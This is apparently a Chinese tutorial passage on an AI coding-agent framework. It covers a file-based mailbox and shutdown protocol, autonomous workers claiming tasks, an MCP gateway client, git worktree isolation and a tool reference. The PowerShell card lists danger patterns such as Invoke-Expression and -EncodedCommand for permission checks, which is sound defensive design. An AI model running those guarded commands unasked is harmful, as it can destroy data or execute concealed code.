```

> **Harness 模式：** `.claude/agents/{type}.md` 存在时，system_prompt 从文件读取——主 Agent 只决定"启动哪个类型"，不能改写子 Agent 的行为指令。`.md` 文件不存在时回退到主 Agent 自行编写 prompt，保证临时一次性子 Agent 也能正常创建。-
>
> 和 Skill fork 模式一样——harness 控制边界，LLM 只负责决策"要不要启动"。

---

#### 第 3 步：Mailbox — 持久化 JSONL inbox + 协议消息

[tools/mailbox.py](tools/mailbox.py) — 基于 JSONL 文件的持久化通信通道。替代旧版内存字典 `_message_queues`。

```
.claude/mailbox/
├── main.jsonl              ← 主 Agent 的 inbox（每行一条 JSON 消息）
├── agent-a1b2c3d4.jsonl    ← 子 Agent 的 inbox
└── requests.json           ← RequestStore（协议请求 pending/approved/rejected 状态）
```

```python
class MailboxManager:
    def send(self, sender, recipient, msg_type, content, ...):
        """往 recipient 的 JSONL 文件追加一行消息"""
        msg = MailboxMessage(msg_id=..., sender=sender, msg_type=msg_type, ...)
        with open(f"{self.mailbox_dir}/{recipient}.jsonl", "a") as f:
            f.write(json.dumps(msg) + "\n")

    def drain(self, agent_name):
        """读出所有消息 → 清空文件 → 返回列表"""
        messages = [解析每一行 JSONL]
        open(path, "w").close()  # 已消费，清空
        return messages

    def broadcast(self, sender, msg_type, content):
        """向所有已知 agent 发消息（'*' 收件人）"""

    # ━ RequestStore ━
    def create_request(self, type, sender, recipient): ...
    def resolve_request(self, request_id, status): ...  # approved/rejected
```

**消息类型：`message`（普通通信）、`broadcast`（广播给所有队友）。请求文件：`shutdown_request--approved/rejected`（关闭协议）为什么要走协议而不是直接 kill？ 子 Agent 可能正在写文件，直接 kill 会留下半截状态。协议让子 Agent 自己决定"现在能不能安全关闭"；`plan_approval_request/response`（审批协议）子 Agent 不能自作主张做危险操作，得先拿到授权；`mode_set_request`（模式切换）Lead 让子 Agent 切换工作模式。.jsonl是消息，requests.json是状态。

**普通消息示例**（Alice 给 Bob 发消息）：

```
SendMessage(to="Bob", message="asyncio 3.13 有哪些新特性？")

→ Bob.jsonl 追加一行:
{"msg_id":"f298...","sender":"Alice","recipient":"Bob",
 "msg_type":"message","content":"asyncio 3.13 有哪些新特性？",...}
```

> 旧版用内存字典 `_message_queues`，进程重启消息全丢。新版 JSONL 文件持久化——消息写磁盘，崩溃恢复后 inbox 仍在。`requests.json` 追踪协议请求状态，避免一次性消息丢失导致不一致。

#### 第 4 步：Agent Loop 轮询 inbox

[agent/loop.py](agent/loop.py) — _run_loop() 每轮迭代开始时：

```python
while True:
    # ... task poller ...

    # ---- Mailbox 轮询（JSONL inbox drain） ----
    from tools.send_message import drain_messages
    from tools.mailbox import SHUTDOWN_REQUEST, SHUTDOWN_APPROVED, SHUTDOWN_REJECTED

    inbox_msgs = drain_messages(agent_name)
    if inbox_msgs:
        for msg in inbox_msgs:
            msg_type = msg.get("msg_type", "message")
            sender = msg.get("from", "unknown")

            if msg_type == SHUTDOWN_REQUEST:
                # 关闭请求 → 高优先级注入，附带 response 指令
                context.messages.append({
                    "role": "user",
                    "content": f"[SHUTDOWN REQUEST from {sender}]\n"
                               f"Request ID: {msg.get('request_id')}\n"
                               f"Respond with SendMessage(to=\"{sender}\", "
                               f"msg_type=\"shutdown_approved\" or \"shutdown_rejected\", ...)"
                })
            elif msg_type in (SHUTDOWN_APPROVED, SHUTDOWN_REJECTED):
                status = "APPROVED" if msg_type == SHUTDOWN_APPROVED else "REJECTED"
                context.messages.append({"role": "user", ...})
            else:
                # 普通消息 → 标准 inbox 格式
                context.messages.append({
                    "role": "user",
                    "content": f"[Inbox from {sender}]\n"
                               f"Summary: {msg.get('summary')}\n\n{msg.get('message')}"
                })
```

> 每轮检查 mailbox。协议消息（shutdown_request 等）以特殊格式注入，附带 response 指令引导 LLM 正确回复。普通消息以标准 inbox 格式注入。



#### 第 5 步：TeamDelete — 解散团队

[tools/team_tools.py](tools/team_tools.py) — TeamDeleteTool.call()：

```python
async def call(self, input_data, context):
    if not _current_team:
        return ToolResult(content="No active team to delete.", is_error=True)

    team_name = _current_team.get("team_name")

    # 检查是否有活跃的非 leader 成员
    team_file = _read_team_file(team_name)
    non_lead = [m for m in team_file.get("members", [])
                if m.get("name") != "team-lead" and m.get("isActive") is not False]
    if non_lead:
        return ToolResult(content=f"Cannot cleanup: {len(non_lead)} active members", is_error=True)

    # 清理团队目录 + 清空当前团队
    _cleanup_team_directories(team_name)
    set_current_team({})
    return ToolResult(content=f"Team {team_name} disbanded.")
```

---

#### 完整协作流程

场景：Lead Agent 在 worktree 隔离区投放 3 个修复任务，2 个 Worker 进入 autonomous 模式自主抢任务并行修复，通过 mailbox 通信，完成后 shutdown。

```
Step 1: 初始化
  main.py → init_mailbox(project_dir) → 创建 .claude/mailbox/
  AgentLoop.run(agent_name="main") → register_agent("main")

Step 2: Lead 进入隔离区 + 投放任务
  LLM: EnterWorktree(name="fix-sprint")
       → .claude/worktrees/fix-sprint/ 创建（含项目文件副本）
       → cwd 切到隔离区

  LLM: TaskCreate(subject="Fix API_KEY", ...)  → .tasks/a_xxx.json
       TaskCreate(subject="Add login validation", ...) → .tasks/a_yyy.json
       TaskCreate(subject="Update SMTP config", ...)  → .tasks/a_zzz.json
       # Lead 只负责投放任务，不指定谁来做

Step 3: Worker 进入 autonomous 模式自主抢任务
  LLM: Agent(subagent_type="code-reviewer",
             prompt="进入 autonomous 模式，扫描 .tasks/ 自主工作",
             autonomous=true)
       → harness 读 .claude/agents/code-reviewer.md → system_prompt
       → register_agent("worker-001")
       → 子 AgentLoop 启动（autonomous=True）

  LLM: Agent(subagent_type="code-reviewer", autonomous=true)
       → register_agent("worker-002")
       → 子 AgentLoop 启动

Step 4: Workers 自主扫描 + 抢占 + 修复
  worker-001 AgentLoop idle 轮询:
    → drain_messages("worker-001") → 空
    → TaskList(filter="available") → 3 个 pending 任务
    → TaskUpdate(task_id="a_xxx", action="claim") → 抢占成功（写入 .tasks/a_xxx.json）
    → 注入 "[AUTONOMOUS TASK] Fix API_KEY" → LLM 执行修复

  worker-002 同时:
    → TaskList → 2 个剩余 pending 任务
    → claim("a_yyy") → 抢占成功
    # 不会抢到同一个任务 — claim 先读后写，第二个 worker 读时 owner 已被设

Step 5: Worker 间 mailbox 通信
  worker-002 修完 auth.py:
    SendMessage(to="worker-001", message="auth.py 输入验证已加，config.py 改好了吗？")
    → mailbox.send() → .claude/mailbox/worker-001.jsonl

  worker-001 下轮 drain:
    → 收到 "[Inbox from worker-002] auth.py done"
    → 回复: SendMessage(to="worker-002", message="config.py 已改好")

Step 6: Autonomous idle → shutdown
  worker-001 修完 t1 又完成 t3 → 再次扫描:
    TaskList(filter="available") → 无可用任务
    → idle 3 轮 → yield "[IDLE: no tasks, shutting down]" → return

  worker-002 修完 t2 → 扫描无任务 → idle 3 轮 → shutdown

Step 7: Lead 收尾
  LLM: ExitWorktree(action="keep") → cwd 切回
  用户手动检查 worktree 中的修改 → git merge

生成的配置文件:
  .claude/worktrees/fix-sprint/           — 隔离区（含所有修改后的文件）
  .claude/mailbox/main.jsonl              — 主 Agent inbox
  .claude/mailbox/worker-*.jsonl          — Worker inbox
  .tasks/a_xxx.json / a_yyy.json / ...    — 任务文件（status=completed, owner=worker-*）
```

> **关键设计决策：Leader 不分配任务，只投放任务。** Worker 在 autonomous 模式下自主扫描 `.tasks/`、自主抢占、自主执行。Leader 不指定"谁做什么"——通过 claim 机制自然负载均衡，避免了集中式调度。Worker 间通过 mailbox 通信协调。



---

### 12. MCP Protocol — JSON-RPC 2.0 网关 + 工具代理 + 资源管理 ⭐⭐⭐⭐

**第 12 步：启动时 main.py 读 `.claude-plugin/plugin.json` → McpClientManager.load_from_plugin() → 创建 McpClient 连网关 → Agent 运行时 LLM 调 ToolSearch 发现 MCP 工具 → MCPTool 通用代理发 JSON-RPC 调用 → ListMcpResources/ReadMcpResource 资源发现**

所属文件：`services/mcp_client.py` — `McpClientManager.load_from_plugin()` → `McpClient._rpc_call()`
        `tools/tool_search.py` — `ToolSearchTool.call()` → `_search_tools_with_keywords()`
        `tools/mcp_tool.py` — `MCPTool.call()`
        `tools/mcp_resources.py` — `ListMcpResourcesTool` / `ReadMcpResourceTool`

MCP (Model Context Protocol) 是 Agent 与外部工具服务器的标准协议。你的 Agent 通过 HTTP JSON-RPC 2.0 连到本地网关（`127.0.0.1:8765`），网关内部管着所有 MCP Server 子进程。Agent 不直接管子进程——只负责 POST JSON，网关负责转发和进程管理。

---

#### 完整调用链（先看全局再拆解）

```
启动时:
  main.py → McpClientManager.load_from_plugin()
    → 读 .claude-plugin/plugin.json
    → 创建 McpClient("gateway", "http://127.0.0.1:8765")

运行时:
  LLM: "有没有能查 GitHub 的工具？"
    → ToolSearch(query="github")
    → 返回: mcp__gateway__fetch, ...

  LLM: MCP(mcp_server="gateway", mcp_tool="fetch", url="https://example.com")
    → MCPTool → McpClientManager.get_client("gateway")
    → POST http://127.0.0.1:8765
        {"jsonrpc":"2.0","method":"fetch","params":{"url":"..."},"id":1}
    → 网关返回: {"jsonrpc":"2.0","result":"页面内容是...","id":1}
    → LLM 拿到网页内容
```

---

#### 第 1 步：启动加载 — plugin.json → McpClientManager → McpClient

你只需要写这个文件（`.claude-plugin/plugin.json`）：

```json
{
  "mcpServers": {
    "gateway": {
      "url": "http://127.0.0.1:8765"
    }
  }
}
```

[main.py](main.py) 启动时自动加载：

```python
mcp_manager = McpClientManager()
mcp_manager.load_from_plugin(config.working_dir)   # ← 读 plugin.json，注册网关
```

[services/mcp_client.py](services/mcp_client.py) — `load_from_plugin()` 内部做的事：

```python
def load_from_plugin(self, project_dir):
    config = json.load(open(".claude-plugin/plugin.json"))
    for name, cfg in config["mcpServers"].items():
        self.add_server(name, cfg["url"], cfg.get("headers"))
        # → 创建 McpClient("gateway", "http://127.0.0.1:8765")
```

`add_server` 和 `get_client` 是底层 API，你不需要手动调。

---

#### 第 2 步：McpClient — JSON-RPC 2.0 通信

[services/mcp_client.py](services/mcp_client.py) — 每个 McpClient 对应一个网关：

```python
class McpClient:
    def __init__(self, url: str, headers: dict = None):
        self.url = url           # 网关地址
        self.headers = headers or {}

    def _post(self, method: str, params: dict = None) -> dict:
        """发送 JSON-RPC 2.0 请求"""
        payload = {"jsonrpc": "2.0", "method": method, "params": params or {}, "id": 1}
        req = Request(self.url, data=json.dumps(payload).encode(),
                      headers={"Content-Type": "application/json"}, method="POST")
        with urlopen(req) as resp:
            return json.loads(resp.read().decode())

    def list_tools(self):    return self._post("tools/list")       # 问网关有什么工具
    def call_tool(self, ...): return self._post(tool_name, args)   # 让网关干活
    def list_resources(self): return self._post("resources/list")  # 问网关有什么资源
```

**三个操作的具体例子（以你的 fetch 网关为例）：**

```
list_tools():
  → POST http://127.0.0.1:8765
  Body: {"jsonrpc":"2.0","method":"tools/list","params":{},"id":1}
  ← {"jsonrpc":"2.0","result":{"tools":[{"name":"fetch","description":"抓取网页"}]},"id":1}

call_tool("fetch", {"url":"https://example.com"}):
  → POST http://127.0.0.1:8765
  Body: {"jsonrpc":"2.0","method":"fetch","params":{"url":"..."},"id":1}
  ← {"jsonrpc":"2.0","result":"页面内容是...","id":1}

list_resources():
  → POST http://127.0.0.1:8765
  Body: {"jsonrpc":"2.0","method":"resources/list","params":{},"id":1}
  ← {"jsonrpc":"2.0","result":{"resources":[...]},"id":1}
```

> 三个操作本质上一样——POST 一段 JSON，网关返回一段 JSON。区别只在 `method` 字段。

---

#### 第 3 步：ToolSearch — MCP 工具发现

[tools/tool_search.py](tools/tool_search.py) — MCP 工具是延迟加载的，LLM 用 ToolSearch 按需发现：

```python
class ToolSearchTool(Tool):
    async def call(self, input_data, context):
        query = input_data["query"]
        # select:<name> → 直接选择
        # 关键词搜索 → CamelCase 拆分 + MCP 前缀解析 + 多维度评分
        matches = _search_tools_with_keywords(query, deferred_tools, ...)
        return ToolResult(content=f"Found {len(matches)} match(es):\n" + ...)
```

**为什么延迟加载？** MCP 服务器可能有很多工具（几十上百个），全部注册到 ToolRegistry 会撑爆 system prompt。LLM 只在需要时调 ToolSearch，按关键词搜，按需加载——token 只在用到时才消耗。

---

#### 第 4 步：MCPTool — 通用工具代理

[tools/mcp_tool.py](tools/mcp_tool.py) — 一个工具代理所有 MCP 服务器工具：

```python
class MCPTool(Tool):
    name = "mcp"
    description = "Call a tool on a connected MCP server."

    async def call(self, input_data: dict, context) -> ToolResult:
        server_name = input_data.pop("mcp_server", None)   # "gateway"
        tool_name = input_data.pop("mcp_tool", None)       # "fetch"
        # input_data 剩下的字段（如 url="https://example.com"）→ 传给 MCP 工具

        if not server_name or not tool_name:
            return ToolResult(content="MCPTool requires mcp_server and mcp_tool.",
                              is_error=True)

        # 1. 找到对应的网关客户端
        client = self._mcp_manager.get_client(server_name)
        if client is None:
            return ToolResult(content=f"MCP server '{server_name}' not found.",
                              is_error=True)

        # 2. 确保已连接（没连就先连）
        if not client.connected:
            await client.connect()

        # 3. 调网关干活 → 前面讲的 JSON-RPC POST
        result = await client.call_tool(tool_name, input_data)
        return ToolResult(content=result)
```

LLM 调 `MCP(mcp_server="gateway", mcp_tool="fetch", url="https://example.com")`，MCPTool 从 `input_data` 中取出 `mcp_server` 和 `mcp_tool` → 找到对应的 `McpClient` → `call_tool("fetch", {"url":...})` → POST JSON-RPC 到网关 → 返回结果。

> MCPTool 不需要为每个 MCP 工具写一个 Python 类——它是通用代理。`mcp_server` + `mcp_tool` 决定路由到哪个网关、调哪个工具。网关有几个工具、新增了什么工具，MCPTool 都不用改代码。



---

### 13. Worktree Isolation — Git 工作区隔离 + 并行实验 ⭐⭐⭐

**第 13 步：LLM 调 EnterWorktree → `worktree_tools.py` → `utils/worktree.py` create_worktree_for_session() → git worktree add → cwd 切换 → 所有工具在隔离区工作 → LLM 调 ExitWorktree → keep_worktree() 保留或 cleanup_worktree() 删除**

所属文件：`utils/worktree.py` — `create_worktree_for_session()` → `cleanup_worktree()` → `keep_worktree()` → `validate_worktree_slug()`
        `tools/worktree_tools.py` — `EnterWorktreeTool.call()` → `ExitWorktreeTool.call()`

`create_worktree_for_session()` 执行 `git worktree add .claude/worktrees/{name} -b claude-worktree-{name}`，创建独立的 working directory。EnterWorktree 把 `context.working_dir` 切到 worktree 路径——所有后续文件操作（Read/Write/Edit/Bash）自然限定在 worktree 内。ExitWorktree(action="keep") 保留分支和目录，ExitWorktree(action="remove") 调 `cleanup_worktree()` 执行 `git worktree remove`，有未提交变更时需要 `discard_changes: true` 确认。可与 Agent 工具配合——子 agent 在 worktree 中运行，多个 worktree 并行实验互不干扰。

---

#### 一句话定义

**Worktree 是 Git 的轻量级分支隔离机制** — 每个 worktree 有独立的 working directory，共享同一个 .git 仓库。Agent 在 worktree 中做的所有文件操作都不会影响主工作区，可以安全地并行实验、同时处理多个任务。

---

#### Git 前置知识（零基础）

worktree 依赖 git，先搞懂 git 基础。

**1. git 是什么**

git 是你电脑上的**本地版本控制工具**，记录代码的每次改动，可以随时回退到任意历史版本。它和 GitHub 完全无关——`git init` 之后你就有版本控制了，不需要联网，不需要上传任何东西。

**2. git 的三个区域**

```
工作区          --git add-->    暂存区          --git commit-->    仓库
（你看到的文件）                （这次要提交的）                  （永久历史快照）
```

- **工作区**：你正在编辑的文件，就是磁盘上的普通文件
- **暂存区**：你决定"这次提交要包含哪些改动"的中间站
- **仓库**：`git commit` 后，改动被永久记录成一个历史版本

为什么要有暂存区？因为你可以改 5 个文件，但只提交其中 3 个——先 `git add` 那 3 个，再 `commit`，另外 2 个留到下次。

**3. 文件颜色是什么意思（VS Code 里的 git 状态）**

这是你现在最困惑的。VS Code 左侧文件树里，文件名旁边会有字母和颜色：

| 颜色/字母 | 含义 | 发生了什么 |
|-----------|------|-----------|
| 🟢 **U**（绿色） | untracked 未跟踪 | 新文件，git 还不认识它，没提交过 |
| 🟡 **M**（黄色） | modified 已修改 | 这个文件之前提交过，现在你改了它 |
| 🔴 **D**（红色） | deleted 已删除 | 这个文件被删掉了 |
| ⚪ 无标记 | 干净 | 文件和上次提交时一模一样 |
| 灰色 | 被忽略 | 在 `.gitignore` 里，git 不管它 |

举个例子：

```
你新建了 demo.py          → 文件名是绿色的 U（git 不认识）
git add demo.py           → 变成绿色的 A（added，已加入暂存）
git commit                → 变白，干净了

你改了 main.py            → main.py 变黄色 M（改动了已跟踪文件）
git commit                → 变白，干净了
```

**4. 基本命令**

```bash
git init                  # 把当前目录变成 git 仓库（只做一次）
git status                # 看哪些文件改了、哪些没提交
git add 文件名            # 把文件加入暂存区
git add -A                # 把所有改动加入暂存区
git commit -m "说明"      # 提交，形成历史版本
git log --oneline         # 看提交历史
```

**5. 分支**

```
master（主分支）:  版本1 --- 版本2 --- 版本3
                                     \
worktree/fix-sprint（新分支）:         \--- 修复 bug
```

每个分支是一条独立的开发线。你在 `worktree/fix-sprint` 分支上改东西，`master` 分支一点不受影响。改完了用 `git merge` 把分支合回 master。

```bash
git branch              # 列出所有分支（当前分支前有 *）
git branch 分支名       # 新建分支
git checkout 分支名     # 切换到某个分支
git merge 分支名        # 把某分支合并到当前分支
```

**6. 为什么 worktree 需要 git**

worktree 做的三件事，全靠 git 提供：

```
1. 复制代码到隔离目录   → git worktree add（git 把仓库检出到新目录）
2. 两边独立改，互不影响 → 靠分支隔离
3. 改完合并回来         → git merge
```

如果项目不是 git 仓库，`git worktree add` 直接报错——因为"复制 + 隔离 + 合并"这套能力是 git 的，不是 worktree 自己写的。

---

#### 两个层面的实现

| 层面 | 文件 | 干什么 |
|------|------|--------|
| **工具层** | [tools/worktree_tools.py](tools/worktree_tools.py) | LLM 可调用的 EnterWorktree / ExitWorktree 工具 |
| **底层** | [utils/worktree.py](utils/worktree.py) | git worktree add/remove、分支命名、变更检测 |

---

#### 第 1 步：底层 git 操作

[utils/worktree.py](utils/worktree.py) — WorktreeSession + 四个核心函数：

```python
@dataclass
class WorktreeSession:
    name: str              # worktree 名称（slug 格式，只含字母数字和横线）
    path: str              # worktree 在磁盘上的绝对路径
    branch: str            # 对应的 git 分支名
    original_dir: str      # 进入前的原始工作目录

def create_worktree_for_session(name: str, base_ref: str = "fresh") -> WorktreeSession:
    """创建 git worktree —— git worktree add <path> -b <branch>"""
    worktree_path = f".claude/worktrees/{name}"
    branch = f"claude-worktree-{name}"
    # git worktree add <path> -b <branch> <base_ref>
    subprocess.run(["git", "worktree", "add", worktree_path, "-b", branch, base])

def cleanup_worktree(session: WorktreeSession):
    """删除 worktree —— git worktree remove <path> --force"""
    subprocess.run(["git", "worktree", "remove", session.path, "--force"])

def keep_worktree(session: WorktreeSession):
    """保留 worktree —— branch 和 worktree 目录都留在磁盘上"""

def validate_worktree_slug(name: str) -> bool:
    """验证 worktree 名称合法性：只含字母、数字、点、下划线、横线，最长 64 字符"""
```

---

#### 第 2 步：EnterWorktree — 创建并切换

[tools/worktree_tools.py](tools/worktree_tools.py) — EnterWorktreeTool.call()：

```python
class EnterWorktreeTool(Tool):
    async def call(self, input_data, context):
        name = input_data.get("name", f"wt_{uuid4().hex[:8]}")

        # 1. 创建 worktree → git worktree add .claude/worktrees/{name}
        session = create_worktree_for_session(name, base_ref="fresh")
        #    → branch: claude-worktree-{name}
        #    → path: .claude/worktrees/{name}

        # 2. 切换工作目录到 worktree
        os.chdir(session.path)

        # 3. 记录原始目录（ExitWorktree 时需要切回来）
        session.original_dir = context.working_dir
        context.working_dir = session.path
        context.extra["worktree_session"] = session

        return ToolResult(content=f"Entered worktree: {session.path}")
```

> `base_ref="fresh"` 表示从 origin/main 分支创建。`base_ref="head"` 表示从当前 HEAD 创建。前者适合独立实验，后者适合在当前工作基础上继续。

---

#### 第 3 步：在 worktree 中工作 —— 完全隔离

进入 worktree 后，所有工具（Read, Write, Edit, Bash, Grep, Glob...）都通过 `context.working_dir` 获取工作目录。因为 `context.working_dir` 已被 EnterWorktree 改为 worktree 路径，所有文件操作自然限定在 worktree 内。

```
用户主工作区:  /project/
Worktree:      /project/.claude/worktrees/exp-001/

Read("config.py")  → /project/.claude/worktrees/exp-001/config.py
Write("new.py")    → /project/.claude/worktrees/exp-001/new.py
Bash("git status") → /project/.claude/worktrees/exp-001/
```

> worktree 内的 git 操作也只影响 worktree 的分支。`git commit` 提交到 `claude-worktree-exp-001` 分支，主分支不受影响。

---

#### 第 4 步：ExitWorktree — 保留或删除

```python
class ExitWorktreeTool(Tool):
    async def call(self, input_data, context):
        action = input_data["action"]       # "keep" | "remove"
        session = context.extra.get("worktree_session")

        if action == "keep":
            keep_worktree(session)
            # branch 保留，worktree 目录保留
            # 用户可以后续 cd 进去继续工作

        elif action == "remove":
            # 安全检查：有未提交变更时需要 discard_changes: true 确认
            if _has_uncommitted_changes(session):
                if not input_data.get("discard_changes"):
                    return ToolResult(content="Worktree has uncommitted changes. "
                                              "Pass discard_changes: true to force remove.",
                                      is_error=True)

            cleanup_worktree(session)
            # git worktree remove + git branch -D

        # 切回原始目录
        os.chdir(session.original_dir)
        context.working_dir = session.original_dir

        return ToolResult(content=f"Exited worktree ({action}).")
```

---

#### 完整工作流

```
Turn 1: LLM 调 EnterWorktree(name="fix-bug-123")
        → git worktree add .claude/worktrees/fix-bug-123 -b claude-worktree-fix-bug-123
        → cwd 切换到 worktree 目录

Turn 2-5: LLM 在 worktree 中工作
        → Edit config.py, Write new_feature.py, Bash "npm test"
        → 所有改动在 worktree 分支上，主分支不受影响

Turn 6: 用户说 "这个方向不对，重来"
        → LLM 调 ExitWorktree(action="remove", discard_changes=True)
        → git worktree remove + git branch -D
        → cwd 切回原始目录

        # 或者用户说 "干得好，保留这个"
        → LLM 调 ExitWorktree(action="keep")
        → branch 和 worktree 保留，用户可以手动合并
```

#### 运行时场景：Agent 用 worktree 完成任务

worktree 不是开发者手动敲命令用的，是 **Agent 在运行时通过工具自动调用**的。完整流程：

```
用户对 mini-agent 说: "帮我修一下注册相关的几个 bug"

第 1 轮 — LLM 决定开隔离区:
  LLM 想: "要改多个文件，先开个 worktree 隔离，避免污染当前代码"
  → 返回 tool_use: EnterWorktree(name="fix-sprint")

AgentLoop 执行 EnterWorktreeTool.call():
  → create_worktree_for_session(slug="fix-sprint")
  → 内部执行 git worktree add -b worktree/fix-sprint .claude/worktrees/fix-sprint
  → cwd 切到 .claude/worktrees/fix-sprint/

第 2-5 轮 — LLM 在隔离区里修 bug:
  → Read("config.py") → 发现 API_KEY 配错了
  → Edit("config.py", old="sk-test-broken", new="sk-live")
  → Edit("src/auth.py") → 加输入验证
  → Bash("python -m pytest") → 测试通过

第 6 轮 — LLM 完成，退出隔离区:
  → ExitWorktree(action="keep")
  → cwd 切回主目录
  → 告诉用户: "3 个 bug 已修复，代码在 worktree/fix-sprint 分支"
```

**关键：这是 LLM 驱动的，不是开发者驱动的。** 用户只说"修一下 bug"，LLM 自己判断"需要隔离"，自己调 `EnterWorktree` 工具，框架自动执行 `git worktree add`，然后 LLM 在隔离区里 Read/Edit 修代码。整个过程用户看不到任何 git 命令。

---

#### 隔离区里发生了什么（文件从哪来）

**前提：项目已经是 git 仓库**（`git init` + 首次 commit）。worktree 是 git 功能，所以必须先有仓库。

执行 `EnterWorktree(name="fix-sprint")` 后：

```
$ git worktree list
E:/.../mini-agent                                     cd625f0 [master]
E:/.../mini-agent/.claude/worktrees/fix-sprint       cd625f0 [worktree/fix-sprint]

$ git branch
* master
+ worktree/fix-sprint
```

**worktree 目录里的文件分三类：**

```
.claude/worktrees/fix-sprint/
├── main.py            ← 第 1 类：git 自动检出（仓库里已有的文件）
├── agent/loop.py      ← 第 1 类
├── TEACHING.md        ← 第 1 类
├── tools/...          ← 第 1 类
├── config.py          ← 第 2 类：demo 埋的 bug 文件（Agent 修复的目标）
├── src/
│   ├── auth.py        ← 第 2 类：bug 文件
│   └── email.py       ← 第 2 类：bug 文件
└── .claude/
    ├── mailbox/       ← 第 3 类：Agent 通信数据（在 worktree 里！）
    ├── .tasks/        ← 第 3 类：任务文件（在 worktree 里！）
    └── teams/         ← 第 3 类：团队配置（在 worktree 里！）
```

**第 1 类：git 自动检出。** `git worktree add` 把仓库 master 分支的所有文件完整检出到 worktree 目录。你不用管拷哪些文件——git 整个仓库都搬过去。

**第 2 类：Agent 修复的目标文件。** demo 在 worktree 里埋了 3 个 bug 文件（`config.py`、`src/auth.py`、`src/email.py`），Agent 抢到任务后 Read/Edit 它们。

**第 3 类：运行时协调数据。** mailbox（Agent 通信）、`.tasks`（任务）、teams（团队）这些是 Agent 干活时产生的数据，**跟着 worktree 走**——Agent 在 worktree 里工作，这些数据就生成在 worktree 的 `.claude/` 里，而不是主目录。

```
主目录 .claude/           worktree .claude/
├── agents/    ← 配置      ├── agents/    ← git 检出
├── hooks/     ← 配置      ├── hooks/     ← git 检出
├── skills/    ← 配置      ├── skills/    ← git 检出
├── worktrees/ ← 入口      ├── mailbox/   ← 运行时数据 ✅
                          ├── .tasks/    ← 运行时数据 ✅
                          └── teams/     ← 运行时数据 ✅
```

> **关键：主目录永远干净。** 配置类文件（agents/hooks/skills）在主目录，运行时数据（mailbox/tasks/teams）在 worktree 里。Agent 干完活，整个 worktree 目录（含它的 mailbox/tasks/teams）可以一起删掉，主目录不受任何影响。

**Agent 干完活后：**

```
主目录（master 分支）:  没有 config.py 改动，没有 mailbox，没有 .tasks，什么都没变
worktree（worktree/fix-sprint 分支）:  有修复后的 config.py/auth.py/email.py + 完整的 mailbox/tasks/teams
```

---

#### 完整的 git 流程

```
1. 主仓库: master 分支，代码干净
2. LLM 调 EnterWorktree → git worktree add → 检出副本 + 开新分支 worktree/fix-sprint
3. LLM 在 worktree 里修 bug → 改动都在 worktree/fix-sprint 分支
4. 用户满意 → git merge worktree/fix-sprint（合回 master）
   用户不满意 → git worktree remove + git branch -D（全删，master 无影响）
```

> **核心价值：** master 分支从头到尾纹丝不动。Agent 修 bug、跑测试、改文件，全在 worktree 副本里。改坏了 `git worktree remove` 删掉，什么都没发生过。改对了 `git merge` 合回主分支。隔离 = 让 Agent 随便折腾，不影响你稳定的代码。

---

#### Worktree + Agent 协作

Worktree 与 Agent 工具天然配合：子 agent 可以在独立的 worktree 中运行，完全隔离。

```
Leader Agent:
  Turn 1: EnterWorktree(name="agent-task-1") → 进入隔离区
  Turn 2: Agent(description="实现 feature X", prompt="写 feature_x.py")
          → 子 agent 的所有文件操作都在 worktree 中
          → 子 agent 完成 → 返回结果
  Turn 3: ExitWorktree(action="keep") → 保留 worktree

  Turn 4: EnterWorktree(name="agent-task-2") → 进入另一个隔离区
  Turn 5: Agent(description="实现 feature Y", prompt="写 feature_y.py")
          → 子 agent 的文件操作在另一个 worktree 中，完全独立

# 两个 worktree 并行存在，互不干扰
```

> **关键设计：worktree 不是子 agent 自动创建的。** 如果每个 Agent task 都自动创建 worktree，磁盘和 git 元数据会快速增长。LLM 在需要隔离时手动调 EnterWorktree，不需要时直接在当前目录工作。



---
---

### 14. Tool Reference — 独立工具速查 ⭐⭐⭐

以下工具在前面的章节中没有独立讲解，这里用参考卡片格式列出每个工具的功能、关键实现细节和使用场景。

---

#### Read / Glob / Grep — 文件系统三件套

| | Read | Glob | Grep |
|---|---|---|---|
| **文件** | [tools/read_tool.py](tools/read_tool.py) | [tools/glob_tool.py](tools/glob_tool.py) | [tools/grep_tool.py](tools/grep_tool.py) |
| **功能** | 读取文件内容（支持 offset/limit 分页） | 通配符匹配文件名 | 正则搜索文件内容 |
| **默认并发安全** | ✅ | ✅ | ✅ |
| **关键实现** | `open(file, encoding='utf-8')` + 行号 | `pathlib.Path.glob(pattern)` | `re` + 命令行风格的 `-A/-B/-C` 上下文 |

> 这三个是 Agent 使用频率最高的工具。它们都是并发安全的（纯读操作），可以在一个 turn 中并行调用多个。Prompt Builder 中明确提示 LLM：用 Read 代替 `cat`，用 Grep 代替 `grep`，用 Glob 代替 `find`。

---

#### BashTool — Shell 命令执行

[tools/bash_tool.py](tools/bash_tool.py)

**关键实现：**
```python
async def call(self, input_data, context):
    proc = await asyncio.create_subprocess_shell(
        command, stdout=PIPE, stderr=PIPE, cwd=cwd
    )
    stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=timeout_ms)
    # Windows: 输出用 sys.getdefaultencoding() 解码（通常是 GBK）
```

**安全特性：** `is_read_only()` 检查命令前缀白名单（`ls`, `cat`, `git status`, `echo`...），只读命令可以被 Permission System 自动放行。非只读命令走完整的 Permission 检查链。

**终端捕获集成：** 命令执行后自动调用 `record_command()` 将输出记录到 TerminalCapture 历史中。

---

#### PowerShellTool — Windows PowerShell

[tools/powershell_tool.py](tools/powershell_tool.py)

**关键实现：**
- 只读 cmdlet 白名单：`Get-Content`, `Get-ChildItem`, `Get-Process`...
- 危险模式检测：`Remove-Item`, `Stop-Process`, `Invoke-Expression`, `-EncodedCommand`
- 安全关注模式：`$()`, `@{`, `=`, `{`, `}`, `.Invoke(`

> PowerShellTool 只在 Windows 上可用。非 Windows 平台调用时直接返回错误。

---

#### TodoWrite — 会话任务清单

[tools/todo_tool.py](tools/todo_tool.py)

**功能：** LLM 维护一个结构化的任务清单，跟踪当前会话中的工作进度。

```python
class TodoWriteTool(Tool):
    def input_schema(self):
        return {
            "type": "object",
            "properties": {
                "todos": {
                    "type": "array",
                    "items": {
                        "properties": {
                            "content": {"type": "string"},
                            "status": {"enum": ["pending", "in_progress", "completed"]},
                            "activeForm": {"type": "string"},
                        }
                    }
                }
            }
        }
```

**与 Session 的集成：** SessionResume 从 transcript JSONL 中倒着扫，提取最后一次 TodoWrite 调用，恢复任务进度。用户 `/resume` 后能看到上次的任务清单。

---

#### WebFetch / WebSearch — 网络访问

[tools/web_tools.py](tools/web_tools.py)

| | WebFetch | WebSearch |
|---|---|---|
| **功能** | 抓取 URL 内容转 Markdown | DuckDuckGo 网页搜索 |
